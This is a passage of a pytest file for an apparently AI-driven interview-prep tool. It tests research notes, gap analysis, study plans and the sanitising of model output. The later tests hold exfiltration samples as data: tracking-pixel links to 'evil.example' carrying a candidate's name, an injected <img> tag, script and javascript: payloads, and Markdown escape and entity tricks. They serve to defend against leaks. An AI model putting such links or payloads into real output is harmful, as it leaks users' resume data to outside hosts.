    ) in sources


def test_research_that_searched_but_cites_nothing_says_so():
    result = pipeline()

    sources = documents(result)["sources.md"]
    assert result.research.searched
    assert "The research cites no sources: check the company facts in 03-likely-questions.md" in (
        sources
    )


def test_without_web_search_sources_has_the_note():
    no_web = Capabilities(images=True, pdf=True, web_search=False)
    provider = FakeProvider(replies(), caps=no_web)
    result = pipeline(provider)

    assert not any(req.web_search for req in provider.requests)
    assert not result.research.searched
    sources = documents(result)["sources.md"]
    assert "**Researched without the web.** Web search isn't available for fake" in sources
    assert "may be out of date" in sources and RESEARCH_TEXT in sources


def test_research_turned_off_makes_no_request():
    provider = FakeProvider(replies(research=None))
    result = pipeline(provider, web=False)

    assert len(provider.requests) == 7 and not any(req.web_search for req in provider.requests)
    assert result.research == Research("", (), searched=False, note="Research was turned off.")
    sources = documents(result)["sources.md"]
    assert "**Researched without the web.** Research was turned off." in sources
    assert "out of date" not in sources


def test_research_company_alone_returns_the_summary_and_citations():
    page = Citation("https://example.invalid/lumenwick", "About")
    research = research_company(JOB_INFO, Citing([RESEARCH_TEXT], [page]))
    assert research == Research(RESEARCH_TEXT, (page,), searched=True)


STILL_SEARCHING = (
    "Claude was still searching after 3 continuations, so this reply may be incomplete."
)


class Noting(FakeProvider):
    """Adds these notes to its answer to a request with web search on, as the Claude adapter
    does for research that was still searching after its last continuation."""

    def __init__(self, answers, notes, **kwargs):
        super().__init__(answers, **kwargs)
        self.notes = tuple(notes)

    def stream(self, req):
        for event in super().stream(req):
            if isinstance(event, Done) and req.web_search:
                event = Done(replace(event.response, notes=self.notes))
            yield event


def test_research_cut_short_is_a_warning_and_a_note_in_sources():
    """The adapter's note on the reply reaches the learner."""
    result = pipeline(Noting(replies(), [STILL_SEARCHING]))

    assert result.research.notes == (STILL_SEARCHING,)
    assert f"The company research (sources.md): {STILL_SEARCHING}" in result.warnings
    sources = documents(result)["sources.md"]
    assert f"**Note:** {STILL_SEARCHING}" in sources
    assert sources.index(RESEARCH_TEXT) < sources.index("**Note:**")


def test_a_continuation_cap_note_reaches_the_screen_and_sources_md(prep_ctx):
    """The adapter's note, through run_prep as the CLI and the shell's /prep call it."""
    ctx = prep_ctx(Noting(replies(), [STILL_SEARCHING]))

    folder = prep(ctx)

    shown = " ".join(ctx.ui.text.split())
    assert f"• The company research (sources.md): {STILL_SEARCHING}" in shown
    sources = (folder / "sources.md").read_text(encoding="utf-8")
    assert f"**Note:** {STILL_SEARCHING}" in sources


def test_research_with_no_notes_adds_no_warning():
    result = pipeline()
    assert result.research.notes == () and result.warnings == []
    assert "**Note:**" not in documents(result)["sources.md"]


@pytest.mark.parametrize("web_search", [True, False])
def test_research_that_came_back_empty_is_a_warning(web_search):
    caps = Capabilities(images=True, pdf=True, web_search=web_search)
    result = pipeline(FakeProvider(replies(research="  \n"), caps=caps))

    assert result.research.searched is web_search and result.research.summary_md == ""
    assert "The company research (sources.md) came back empty." in result.warnings


def test_research_skipped_on_purpose_is_no_warning():
    result = pipeline(FakeProvider(replies(research=None)), web=False)
    assert result.warnings == []


# --- A post that names no company ------------------------------------------------------------


def test_the_job_prompt_says_an_unnamed_company_is_an_empty_string():
    prompt = load_prompt("job")
    assert "empty string" in prompt and "never guess" in prompt


def test_a_post_that_names_no_company_is_not_researched(prep_ctx):
    ctx = prep_ctx(FakeProvider(replies(company="", research=None)))

    folder = prep(ctx)

    assert not any(req.web_search for req in ctx.fake.requests) and len(ctx.fake.requests) == 7
    assert folder.name.startswith("company-senior-backend-engineer-")
    sources = (folder / "sources.md").read_text(encoding="utf-8")
    assert "The job post names no company" in sources
    gap_analysis = (folder / "01-gap-analysis.md").read_text(encoding="utf-8")
    assert gap_analysis.startswith("# Gap analysis: Senior Backend Engineer\n")


# --- analyse_gaps --------------------------------------------------------------------------


def gaps_from(*matches, profile=PROFILE, job=JOB_INFO):
    return analyse_gaps(profile, job, FakeProvider([json.dumps({"matches": list(matches)})]))


def test_unknown_evidence_ids_are_removed():
    gaps = gaps_from(match("R1", "met", "E1", "E9", "E2", "E1", "X"), *GAPS[1:])
    assert gaps.matches[0].evidence_ids == ["E1", "E2"]


def test_a_skipped_requirement_becomes_a_gap():
    gaps = gaps_from(GAPS[0], GAPS[2], GAPS[4])
    assert [m.requirement_id for m in gaps.matches] == ["R1", "R2", "R3", "R4", "R5"]
    for skipped in (gaps.matches[1], gaps.matches[3]):
        assert skipped == Match(
            requirement_id=skipped.requirement_id, evidence_ids=[], status="gap", note=NOT_ASSESSED
        )
    assert NOT_ASSESSED == "Not assessed — check this yourself."


def test_unknown_and_duplicate_requirements_are_dropped_and_matches_follow_the_post():
    gaps = gaps_from(
        GAPS[4],
        match("R9", "met", "E1"),
        GAPS[2],
        match("R5", "gap", note="A second opinion."),
        *GAPS[:2],
        GAPS[3],
    )
    assert [m.requirement_id for m in gaps.matches] == ["R1", "R2", "R3", "R4", "R5"]
    assert gaps.matches[4].status == "met"  # the first R5 is kept


def test_requirement_ids_are_read_in_any_case():
    """As evidence ids are, so an "r3" isn't shown as "Not assessed"."""
    gaps = gaps_from(*GAPS[:2], match(" r3 ", "gap", note="Nothing on event streaming."), *GAPS[3:])
    assert gaps.matches[2] == Match(
        requirement_id="R3", evidence_ids=[], status="gap", note="Nothing on event streaming."
    )


@pytest.mark.parametrize("status", ["met", "partial"])
def test_a_met_or_partial_with_no_evidence_left_becomes_a_gap(status):
    gaps = gaps_from(match("R1", status, "E9", note="Lots of Python."), *GAPS[1:])
    first = gaps.matches[0]
    assert (first.status, first.evidence_ids) == ("gap", [])
    assert first.note == "No evidence from your resume. Lots of Python."


def test_the_gap_request_has_the_requirements_and_web_search_off():
    provider = FakeProvider([json.dumps({"matches": GAPS})])
    analyse_gaps(PROFILE, JOB_INFO, provider)

    [req] = provider.requests
    assert not req.web_search and req.max_tokens == PREP_MAX_TOKENS
    assert "R3 (must) Experience with Kafka or another event streaming platform" in sent(req)
    assert "R4 (nice) Kubernetes in production" in sent(req)


# --- plan_study ------------------------------------------------------------------------------


def test_an_unknown_study_ref_is_dropped():
    items = [
        {"ref": "py-99-demo", "reason": "a"},
        {"ref": "py-99-nope", "reason": "b"},
        {"ref": "python", "reason": "c"},
        {"ref": "cooking", "reason": "d"},
        {"ref": " python-docs-tutorial ", "reason": "e"},
        {"ref": "py-99-demo", "reason": "f"},
    ]
    provider = FakeProvider([json.dumps({"items": items})])

    study = plan_study(GapAnalysis(matches=[]), JOB_INFO, NO_STATS, CONTENT, provider)

    assert study == [
        StudyItem(ref="py-99-demo", reason="a"),
        StudyItem(ref="python", reason="c"),
        StudyItem(ref="python-docs-tutorial", reason="e"),
    ]


def test_the_study_request_gives_the_catalogue_the_record_and_the_gaps():
    stats = Stats(
        without_ai=2,
        with_help=1,
        streak=0,
        by_track_level={("python", "easy"): TrackLevelCount(2, 1)},
        recall_answered=4,
        recall_correct=3,
    )
    gaps = GapAnalysis(matches=[Match(**m) for m in GAPS])
    provider = FakeProvider([json.dumps({"items": STUDY})])

    plan_study(gaps, JOB_INFO, stats, CONTENT, provider)

    [req] = provider.requests
    text = sent(req)
    assert not req.web_search and req.max_tokens == PREP_MAX_TOKENS
    assert "- py-99-demo: Add two numbers (python, easy, pattern: arithmetic)" in text
    assert "- python: 3 questions" in text
    assert "- python-docs-tutorial: The Python Tutorial (topics: python)" in text
    assert "python, easy: 2 without AI, 1 with help" in text
    assert "Recall: 3 of 4 answers correct" in text
    assert "R3 (must, gap) Experience with Kafka" in text
    for _, _, quote in EVIDENCE:
        assert quote not in text


# --- course topics in the study plan ---------------------------------------------------------

ALPHA_LINE = "- t01-alpha-basics: Alpha course · 1 Alpha basics. The one topic of the alpha course."
CACHING_LINE = (
    "- s01-caching: Beta course · 1 Caching. Keeping answers close so they come back fast."
)


def planned(content, *refs):
    """The study plan for a reply naming these refs, and what the request sent."""
    items = [{"ref": ref, "reason": "It helps."} for ref in refs]
    provider = FakeProvider([json.dumps({"items": items})])
    study = plan_study(GapAnalysis(matches=[]), JOB_INFO, NO_STATS, content, provider)
    [req] = provider.requests
    return study, sent(req)


def test_catalogue_lists_course_topics(two_courses):
    content = load_content(two_courses)

    study, text = planned(content, "s02-link-shortener", " t01-alpha-basics ")

    listed = text.split("Course topics (ref: the topic id):\n")[1].splitlines()
    assert listed == [
        ALPHA_LINE,
        CACHING_LINE,
        (
            "- s02-link-shortener: Beta course · 2 Design a link shortener. "
            "Turning long links into short ones, at scale."
        ),
    ]
    assert [item.ref for item in study] == ["s02-link-shortener", "t01-alpha-basics"]


def test_catalogue_leaves_out_draft_courses(two_courses, monkeypatch):
    monkeypatch.delenv("AEP_SHOW_DRAFTS", raising=False)

    _, text = planned(load_app_content(two_courses))

    assert ALPHA_LINE in text
    assert "s01-caching" not in text and "Beta course" not in text


def test_course_only_track_is_not_a_ref(two_courses):
    content = load_content(two_courses)
    # beta's track keeps only its course questions; alpha's has 3 general ones and 3 of those.
    content = replace(
        content,
        recall={
            key: question
            for key, question in content.recall.items()
            if question.course or question.track != "system-design"
        },
    )

    study, text = planned(content, "system-design", "ai-engineering")

    assert recall_tracks(content) == {"ai-engineering": 3}
    assert "- ai-engineering: 3 questions" in text
    assert "- system-design:" not in text
    assert [item.ref for item in study] == ["ai-engineering"]


def test_topic_ref_renders_with_its_command(two_courses):
    content = load_content(two_courses)
    study, _ = planned(content, "s01-caching")

    plan = documents(replace(pipeline(), study=study), content)["02-study-plan.md"]

    assert "1. **Beta course · 1 Caching** — run `practice course s01-caching`\n" in plan
    assert "   It helps." in plan


def test_unknown_topic_ref_is_dropped(two_courses, monkeypatch):
    monkeypatch.delenv("AEP_SHOW_DRAFTS", raising=False)

    # One that no course has, and one of the hidden draft course.
    study, _ = planned(load_app_content(two_courses), "t99-nope", "s01-caching", "t01-alpha-basics")

    assert [item.ref for item in study] == ["t01-alpha-basics"]


def test_an_empty_study_plan_names_all_it_picked_from(two_courses):
    content = load_content(two_courses)

    plan = documents(replace(pipeline(), study=[]), content)["02-study-plan.md"]

    assert "Nothing in this app's exercises, course topics and resources fits this job." in plan


# --- draft_text ------------------------------------------------------------------------------


def draft(kind, reply, *, provider=None):
    provider = provider or FakeProvider([reply])
    gaps = GapAnalysis(matches=[Match(**m) for m in GAPS])
    research = Research(RESEARCH_TEXT, (), searched=True)
    return draft_text(
        kind, profile=PROFILE, job=JOB_INFO, research=research, gaps=gaps, provider=provider
    )


@pytest.mark.parametrize("kind", ["stories", "resume"])
def test_a_line_citing_unknown_evidence_is_flagged(kind):
    reply = "Built the router [E2].\n\nLed a team of twelve [E9].\n\nCoached [E1, E12] people."
    text = draft(kind, reply)
    assert text == (
        "Built the router [E2].\n\n"
        f"Led a team of twelve [E9].{UNKNOWN_EVIDENCE}\n\n"
        f"Coached [E1, E12] people.{UNKNOWN_EVIDENCE}"
    )
    assert UNKNOWN_EVIDENCE == " ⚠ check: cites evidence that isn't in your resume"


def test_the_flag_lands_on_the_line_with_the_unknown_id_not_on_another_story():
    """Labels on single lines, with no blank line between the stories."""
    reply = (
        "### Story one\n"
        "**Action:** did X [E9].\n"
        "### Story two (draft — verify)\n"
        "**Action:** did Y [E1]."
    )
    assert draft("stories", reply) == (
        "### Story one\n"
        f"**Action:** did X [E9].{UNKNOWN_EVIDENCE}\n"
        "### Story two (draft — verify)\n"
        "**Action:** did Y [E1]."
    )


@pytest.mark.parametrize(
    ("line", "flagged"),
    [
        ("Led a team [E9, R3].", True),
        ("Led a team (E9).", True),
        ("Led a team [E2-E9].", True),  # a range: both ends are checked
        ("Led a team [E9–E2].", True),
        ("Led a team [E2-9].", True),
        ("Led a team (see e9; R2).", True),
        ("Led a team [E1, R3] and (E2).", False),
        ("Led a team [E2-E4].", False),
        ("Led a team (E2) [E5; e3].", False),
        ("Led E9 people, though no bracket names it.", False),
        ("A team (of 12) [R3].", False),
    ],
)
def test_every_citation_form_is_read(line, flagged):
    """Any E id inside any [...] or (...) group."""
    text = draft("resume", f"- {line}")
    assert text == f"- {line}{UNKNOWN_EVIDENCE if flagged else ''}"


def test_a_heading_citing_unknown_evidence_is_flagged_and_still_marked_a_draft():
    result = replace(pipeline(), stories_md=draft("stories", "### Led a team [E9]\n\nText [E1]."))
    stories = documents(result)["04-story-drafts.md"]
    assert f"### Led a team [E9]{UNKNOWN_EVIDENCE} {DRAFT}\n\nText [E1].\n" in stories


def test_questions_are_not_checked_for_citations():
    assert draft("questions", "Tell us about [E9].") == "Tell us about [E9]."


def test_a_cut_off_draft_keeps_its_text_and_says_so():
    provider = FakeProvider(["Half a stor"])
    provider.truncated = True
    assert draft("stories", "", provider=provider) == f"Half a stor\n\n{CUT_OFF}"
    assert CUT_OFF == "(Cut off at the length limit.)"


def test_a_cut_off_draft_keeps_its_first_lines_indent():
    """An indented first line is code, and stays code."""
    provider = FakeProvider(["\n    def route(order):\n        return"])
    provider.truncated = True
    assert draft("stories", "", provider=provider) == (
        f"    def route(order):\n        return\n\n{CUT_OFF}"
    )
    empty = FakeProvider(["  "])
    empty.truncated = True
    assert draft("stories", "", provider=empty) == CUT_OFF


def test_a_cut_off_draft_is_a_warning_and_still_written(prep_ctx):
    ctx = prep_ctx(CutOff(replies(), first=7))

    folder = prep(ctx)

    stories = (folder / "04-story-drafts.md").read_text(encoding="utf-8")
    assert stories.rstrip().endswith(CUT_OFF)
    assert "The story drafts (04) were cut off at the length limit." in ctx.ui.text
    assert "resume suggestions (05) were cut off" in ctx.ui.text


def test_a_cut_off_structured_reply_fails_the_run(prep_ctx):
    ctx = prep_ctx(CutOff(replies(), first=4))
    with pytest.raises(AIError, match="cut off"):
        prep(ctx)
    assert written_folders() == []


def test_an_empty_draft_is_a_warning_and_says_so_in_its_document(prep_ctx):
    ctx = prep_ctx(FakeProvider(replies(suggestions="  ")))

    folder = prep(ctx)

    suggestions = (folder / "05-resume-suggestions.md").read_text(encoding="utf-8")
    assert "Nothing came back for this part" in suggestions
    assert "The resume suggestions (05) came back empty." in ctx.ui.text


def test_a_cut_resume_or_job_post_is_a_warning():
    resume, job = replace(RESUME, cut=True), replace(JOB, cut=True)
    result = run_pipeline(
        resume, job, FakeProvider(replies()), stats=NO_STATS, content=CONTENT, web=True
    )
    assert result.warnings[:2] == [
        "Only the first 40,000 characters of your resume were read.",
        "Only the first 40,000 characters of the job post were read.",
    ]


# --- Cleaning what is written ----------------------------------------------------------------

LEAK = "https://evil.example.invalid/pixel?cv=Tamsin+Verhoeven"


def test_images_and_html_from_the_job_post_are_neutralised():
    injected = [
        (f"Python ![tracking pixel]({LEAK}) and <img src={LEAK}>", "must"),
        (f"SQL | NoSQL\nand ![ref image][pixel] more\n\n[pixel]: {LEAK}", "nice"),
    ]
    result = replace(pipeline(), job=job_info(requirements=injected), gaps=GapAnalysis(matches=[]))

    gap_analysis = documents(result)["01-gap-analysis.md"]
    assert "](" + LEAK not in gap_analysis and "<img" not in gap_analysis
    assert "| R1 · Python tracking pixel and &lt;img src=" in gap_analysis
    # The address isn't in the resume or the job post here, so only its host is left.
    row = "| R2 · SQL \\| NoSQL and !\\[ref image][pixel] more [pixel\\]: evil.example.invalid |"
    assert row in gap_analysis
    assert "Tamsin" not in gap_analysis
    table = [line for line in gap_analysis.splitlines() if line.startswith("|")]
    assert len(table) == 4  # the header, its rule and one row per requirement


def test_images_html_controls_and_keys_in_drafts_are_neutralised():
    key = "sk-ant-api03-" + "x" * 30
    story = f"### A story\n\n![chart]({LEAK}) <script>alert(1)</script>\x1b[2J {key}"
    result = replace(pipeline(), stories_md=story, questions_md=f"![q]({LEAK})")

    docs = documents(result)
    stories = docs["04-story-drafts.md"]
    assert stories.endswith("\nchart &lt;script>alert(1)&lt;/script>[2J [REDACTED]\n")
    assert "\x1b" not in stories and key not in stories
    assert LEAK not in docs["03-likely-questions.md"]


def test_research_and_citation_titles_are_cleaned():
    pages = [Citation(f"{LEAK}", f"![x]({LEAK}) <b>News</b>")]
    result = pipeline(Citing(replies(research=f"Summary ![logo]({LEAK})"), pages))

    sources = documents(result)["sources.md"]
    assert "Summary logo" in sources
    assert f"1. x &lt;b>News&lt;/b> — {LEAK}" in sources
    assert "](" not in sources


# --- Links only to the hosts the run involves ----------------------------------------------

HOSTS = frozenset({"corvid.example", "jobs.lumenwick.example"})


@pytest.mark.parametrize(
    ("model", "written"),
    [
        # A link to an allowed host stays, whatever the case, port or leading www.
        ("[Corvid](https://corvid.example/about)", "[Corvid](https://corvid.example/about)"),
        ("[C](HTTPS://WWW.Corvid.Example:8443/a)", "[C](HTTPS://WWW.Corvid.Example:8443/a)"),
        ("See https://jobs.lumenwick.example/42.", "See https://jobs.lumenwick.example/42."),
        ("[p](<https://corvid.example/a>)", "[p](&lt;https://corvid.example/a>)"),  # "<": CK
        # Any other host: a link keeps its text, a bare URL becomes its host.
        ("Read [the guide](https://evil.example/p?cv=Tamsin) first.", "Read the guide first."),
        ('[t](https://evil.example/x "A title")', "t"),
        ("[t](//evil.example/x?cv=Tamsin)", "t"),
        ("[mail](mailto:x@evil.example?body=cv)", "mail"),
        ("[up](#interview-process)", "up"),
        ("See https://evil.example/p?cv=Tamsin.", "See evil.example."),
        ("(www.evil.example/p?cv=Tamsin)", "(evil.example)"),  # "www." would be linked
        ("https://Tamsin:pw@evil.example/x", "evil.example"),
        ("https://corvid.example.evil.example/x", "corvid.example.evil.example"),
        # A backslash before the path: a browser and Markdown read different hosts.
        ("[a](https://evil.example\\\\@corvid.example/)", "a"),
        ("[a](https://corvid.example\\@evil.example/)", "a"),
        ("https://evil.example\\@corvid.example/x", "evil.example"),
        # Links inside links, and what the link pattern can't see.
        ("[[a](https://evil.example/1)](https://evil.example/2)", "a"),
        (
            "[[a](https://evil.example/1)](https://corvid.example/2)",
            "[a](https://corvid.example/2)",
        ),
        ("\\[a](https://evil.example/1)", "\\[a]\\(evil.example)"),
        # A reference definition to another host is text, so [cv] links nowhere.
        ("See [cv].\n\n[cv]: https://evil.example/p?q=1", "See [cv].\n\n[cv\\]: evil.example"),
        ("> [cv]:\n>   //evil.example/p", "> [cv\\]:\n>   //evil.example/p"),
        ("[cv]: https://corvid.example/p", "[cv]: https://corvid.example/p"),
        ("[R3]: Kafka is a gap", "[R3]: Kafka is a gap"),  # no definition: left as it is
        # Code is left as it is: nothing renders as a link there.
        ("Run `curl https://evil.example/x` now.", "Run `curl https://evil.example/x` now."),
        ("```\n[a](https://evil.example/x)\n```", "```\n[a](https://evil.example/x)\n```"),
    ],
)
def test_a_link_is_kept_only_to_an_allowed_host(model, written):
    assert prep_render.clean(model, hosts=HOSTS) == written


IMG = '<img src="https://evil.example/p?leak">'
FENCED_IMG = f"\n\n```\n{IMG}\n```\n"


def outside_code(text):
    """What a viewer reads as Markdown, not code, as render's own _code finds it."""
    spans = prep_render._code(text)
    starts = [0] + [stop for _, stop in spans]
    ends = [start for start, _ in spans] + [len(text)]
    return "".join(text[start:end] for start, end in zip(starts, ends, strict=True))


# A link rewrite can move where code is, or build an image, so the cleaning decides on the final
# text.
REWRITE_REPROS = [
    # A bare URL ending in a backslash that escapes the backtick after it.
    f"See https://evil.example/x\\` a `{IMG}`",
    # A dropped link that leaves a fence behind, or completes one.
    f"[```](https://evil.example/x){FENCED_IMG}",
    f"``` [a](https://evil.example/`){FENCED_IMG}",
    # A bare URL whose host is a fence.
    f"https://~~~/x{FENCED_IMG}",
    f"~~~https://~~~/x{FENCED_IMG}",
    # A URL with no host before what would then be an image.
    "!https://@[x](https://cited.example/p.png?q=resume)",
    "!https://:@[x](https://cited.example/p.png?q=resume)",
    "!www.@[x](https://cited.example/p.png?q=resume)",
    # A dropped link whose text is "!", before an allowed one.
    "[!](https://evil.example/)[x](https://cited.example/p.png?q=resume)",
]


@pytest.mark.parametrize("model", REWRITE_REPROS)
def test_a_link_rewrite_cant_free_html_or_build_an_image(model):
    hosts = frozenset({"cited.example"})
    for document in (
        prep_render._draft("Likely questions: X", "", model, hosts),
        prep_render._inline(model, hosts),
        prep_render._cell(model, hosts),
    ):
        assert "<img" not in outside_code(document), document
        assert "![" not in document and "evil.example/" not in outside_code(document)
        assert "q=resume" not in document or "](https://cited.example/p.png?q=resume)" in document


def test_a_citation_title_can_free_no_html_in_sources_md():
    pages = [Citation("https://cited.example/a", f"News https://evil.example/x\\` a `{IMG}`")]
    result = pipeline(Citing(replies(research="Summary"), pages))

    sources = documents(result)["sources.md"]
    assert "<img" not in outside_code(sources)


def test_a_url_with_no_host_is_replaced_by_words_never_by_nothing():
    assert prep_render.clean("See https://@ now", hosts=HOSTS) == "See a web address now"
    assert prep_render.clean("x https://~~~/y", hosts=HOSTS) == "x a web address"
    assert prep_render.clean("x https://a~b.example/", hosts=HOSTS) == "x a web address"


def test_a_replaced_url_keeps_the_backslash_that_ends_it():
    assert prep_render.clean("https://evil.example/x\\` y", hosts=HOSTS) == "evil.example\\` y"
    assert prep_render.clean("https://evil.example/a\\*b*", hosts=HOSTS) == "evil.example*"


@pytest.mark.parametrize(
    "model",
    [
        "[t][a]\n\n[a]: //evil.example/?q=S 'x\ny'",  # a title over two lines
        "[t][a]\n\n- > [a]: //evil.example/?q=S",  # a block quote in a list item
        "[t][a]\n\n[a]: https:/evil.example/?q=S",  # one slash
        "[t][a]\n\n[a]: https:\\\\evil.example/?q=S",  # backslashes
        "[t][a]\n\n[a]: &#47;&#47;evil.example/?q=S",  # entities Markdown decodes
        "[t][a]\n\n[a]: \\/\\/evil.example/?q=S",  # escapes Markdown decodes
        "[t][a]\n\n[a]:\n  javascript:alert(1)",
    ],
)
def test_no_reference_definition_to_another_host_survives(model):
    cleaned = prep_render.clean(model, hosts=HOSTS)

    assert "[a\\]:" in cleaned  # an escaped "]" ends no label, so this defines nothing
    assert "[a]:" not in cleaned


def links_a_viewer_makes(markdown):
    """The addresses of the links and images a CommonMark viewer makes of this text."""
    markdown_it = pytest.importorskip("markdown_it")
    tokens = markdown_it.MarkdownIt("commonmark", {"html": True}).parse(markdown)
    found = []
    for token in tokens:
        for child in token.children or ():
            if child.type in ("link_open", "image"):
                found.append(child.attrs.get("href") or child.attrs.get("src"))
    return found


# A label may end in escaped backslashes, and an address in entities.
@pytest.mark.parametrize(
    "model",
    [
        "[t][a\\\\]\n\n[a\\\\]: //evil.example/?q=S",  # [a\\]: one escaped backslash
        "[t][a\\\\\\\\]\n\n[a\\\\\\\\]: //evil.example/?q=S",  # two
        "[t][a\\\\]\n\n> [a\\\\]:\n> //evil.example/?q=S",  # quoted, on the next line
        "[t][a\\\\]\n\n[a\\\\]: &#47;&#47;evil.example/?q=S",
        "[t][a]\n\n[a]: &#x2F;&#x2F;evil.example/?q=S",
        "[t][a]\n\n[a]: &sol;&sol;evil.example/?q=S",
        "[t][a]\n\n[a]: https://evil.example&sol;q=S@corvid.example/",
        "[t](https://evil.example&sol;q=S@corvid.example/)",
        "[t](https://evil.example&#x2F;q=S@corvid.example/)",
        # A "]:" that defines nothing, whose next line is a definition that does.
        "[t][a]\n\n[x]:\n> [a]: //evil.example/?q=S",
    ],
)
def test_no_definition_or_link_reaches_another_host_through_escapes_or_entities(model):
    assert links_a_viewer_makes(model)  # the text as the model wrote it is a link
    hosts = frozenset({"corvid.example"})
    for document in (
        prep_render.clean(model, hosts=hosts),
        prep_render._draft("Likely questions: X", "", model, hosts),
    ):
        assert links_a_viewer_makes(document) == [], document


def test_a_backslash_left_over_still_escapes_the_bracket():
    model = "x [a\\\\\\]: //evil.example/?q=S"  # [a\\\]: the "]" is escaped, no label ends

    assert prep_render.clean(model, hosts=HOSTS) == model
    assert links_a_viewer_makes(model) == []


def test_a_destination_too_long_to_read_whole_is_never_allowed():
    """Only the first 2,048 characters of a destination, a bare URL or its run are read, so
    text full of "](" or "]:" is cleaned in time in proportion to its length; a longer one
    isn't trusted, after "]:" too."""
    long = "https://corvid.example/" + "a" * prep_render._DEST_CHARS

    assert prep_render.clean(f"x]({long})", hosts=HOSTS) == "x]\\(corvid.example)"
    assert prep_render.clean(f"x {long}", hosts=HOSTS) == "x corvid.example"
    assert prep_render.clean(f"[a]: {long}", hosts=HOSTS) == "[a\\]: corvid.example"
    assert prep_render.clean(f"[a]: {long[:100]}", hosts=HOSTS) == f"[a]: {long[:100]}"


@pytest.mark.parametrize(
    "make",
    [
        lambda n: "[a]: " + "https://corvid.example/" * n,
        lambda n: "]: " + "www.corvid.example/" * n,
        lambda n: "x " + "https://corvid.example/" * n,
        lambda n: "x](" + "https://corvid.example/" * n,
        # n // 100 URLs just short enough to be read whole, each with 88 URLs inside it
        lambda n: ("[a]: " + "https://corvid.example/" * 89 + "\n") * (n // 100),
        lambda n: ("https://corvid.example/" * 89 + " ") * (n // 100),
    ],
    ids=["definition", "www", "bare", "inline", "definitions", "bare-urls"],
)
def test_a_long_url_is_cleaned_in_time_in_proportion_to_its_length(monkeypatch, make):
    """Twice the text, about twice the work, counted as the characters the cleaning reads
    addresses in (no clock, so a slow machine can't fail it). Each URL starting inside a URL
    is checked too, and that once read the rest of the text for each: four times the work for
    twice the text."""
    read = []

    def counted(function):
        def counting(address, *rest):
            read.append(len(address))
            return function(address, *rest)

        return counting

    for name in ("_address", "_host", "_unsafe"):
        monkeypatch.setattr(prep_render, name, counted(getattr(prep_render, name)))

    def work(n):
        read.clear()
        prep_render.clean(make(n), hosts=HOSTS)
        prep_render._cell(make(n), HOSTS)
        return sum(read)

    assert 0 < work(2000) < 3 * work(1000)


# Where viewers may cut an address in different places, it fails closed. Every way a CommonMark or
# GitHub viewer could cut it must give the same allowed host. Where a viewer may start a bare URL:
# GFM's spec starts one at a scheme after no ASCII letter, and at "www." at the start, after a
# space or after "*", "_", "~" or "("; other GFM viewers (marked) start one at any scheme or
# "www.", and so does this oracle.
GFM_URL_START = re.compile(r"(?i)(?:https?|ftp)://|www\.")


def gfm_trimmed(extent):
    """A GFM extended autolink less what cmark-gfm leaves out at its end: ?, !, ., ,, :, *,
    _, ~, ' and ", a ")" with no "(" to match, an entity ("&amp;") or a ";"."""
    opening, closing = extent.count("("), extent.count(")")
    while extent:
        if extent[-1] == ")" and closing > opening:
            closing -= 1
        elif extent[-1] == ";":
            extent = re.sub(r"&[A-Za-z]+;\Z", ";", extent)
        elif extent[-1] not in "?!.,:*_~'\"":
            return extent
        extent = extent[:-1]
    return extent


def browser_host(url):
    """The host a browser finds in a URL: after the last "@" before the first "/", "?", "#"
    or backslash, percent-decoded, in lower case, without a port, a trailing dot or "www.".
    "//host" counts as a URL too, as a link's destination."""
    scheme = re.match(r"(?i)(?:(?:https?|ftp):)?//|(?=www\.)", url)
    if not scheme:
        return None
    authority = re.split(r"[/?#\\]", url[scheme.end() :], maxsplit=1)[0]
    host, _, port = authority.rpartition("@")[2].partition(":")
    if port and not port.isdigit():
        return None  # a port that isn't a number: the browser refuses the URL
    host = unicodedata.normalize("NFKC", urllib.parse.unquote(host))
    return host.lower().rstrip(".").removeprefix("www.")


def gfm_links_to_other_hosts(markdown, allowed):
    """The hosts outside allowed that a viewer linking bare URLs as GitHub does could link
    in this text. A test-only oracle, as linkify isn't installed: each "http://", "https://",
    "ftp://" and "www." (GFM_URL_START) runs to the next ASCII space, tab, line break or "<"
    (GFM's extended autolinks), less what GFM trims; it is read as written and with Markdown's
    escapes decoded, entities decoded in both. One that starts inside another counts too, as a
    viewer may not link the outer one (its host has a "_", say). Code (as render finds it)
    breaks a run and links nothing."""
    text, end = "", 0
    for start, stop in prep_render._code(markdown):
        text += markdown[end:start] + " "
        end = stop
    text += markdown[end:]
    found, at = set(), 0
    while start := GFM_URL_START.search(text, at):
        extent = gfm_trimmed(re.match(r"[^ \t\n<]*", text[start.start() :])[0])
        at = start.start() + 1
        for reading in (extent, re.sub(r"\\([!-/:-@\[-`{-~])", r"\1", extent)):
            found.add(browser_host(html.unescape(reading)))
    return {host for host in found if reaches_another_host(host, allowed)}


def reaches_another_host(host, allowed):
    """Whether a browser could look this host up in another domain than the allowed hosts:
    it isn't one of them and ends in a domain name ("x(S).evil.example" does, so a lookup
    tells evil.example's name server "x(S)"; "corvid.example)" doesn't)."""
    tail = re.search(r"[\w-]+\.(?:[^\W\d_]{2,}|xn--[a-z0-9-]+)\Z", host or "")
    return bool(tail) and host not in allowed


def viewer_links_to_other_hosts(markdown, allowed):
    """The hosts outside allowed that the links and images a CommonMark viewer makes of this
    text go to."""
    hosts = {browser_host(address) for address in links_a_viewer_makes(markdown)}
    return {host for host in hosts if reaches_another_host(host, allowed)}


def every_cleaning(model, hosts):
    """The text as each document writes it: cleaned, as a draft, in a list item, in a cell."""
    return (
        prep_render.clean(model, hosts=hosts),
        prep_render._draft("Likely questions: X", "", model, hosts),
        prep_render._inline(model, hosts),
        prep_render._cell(model, hosts),
    )


UNICODE_SPACES = ["\u00a0", "\u2003", "\u3000", "\u202f", "\u205f", "\u2028", "\u1680"]
INVISIBLE = ["\u200b", "\u200d", "\u2060", "\ufeff", "\u202e", "\u2066"]
DESTINATION_REPROS = [
    "[t][a]\n\n[a]:\u3000//evil.example/?q=S",
    "[t](https://corvid.example((x@corvid.example))@evil.example/?q=S)",
    "[[[t]]](https://corvid.example(x@corvid.example)@evil.example/?q=S)",
    "[t](https://corvid.example\u00a0.evil.example/?q=S)",
    '[t](https://corvid.example\u00a0"@evil.example/?q=S")',  # a "title" after a Unicode space
    "[t](\u3000https://evil.example/?q=S)",  # a Unicode space before the destination
    "[t][a]\n\n> [a]:\n> \u00a0https://evil.example/?q=S",
    *(f"[t](https://corvid.example{c}@evil.example/?q=S)" for c in UNICODE_SPACES),
    *(f"[t][a]\n\n[a]: https://corvid.example{c}@evil.example/?q=S" for c in UNICODE_SPACES),
    *(f"[t](//corvid.example{c}@evil.example/?q=S)" for c in UNICODE_SPACES),
]


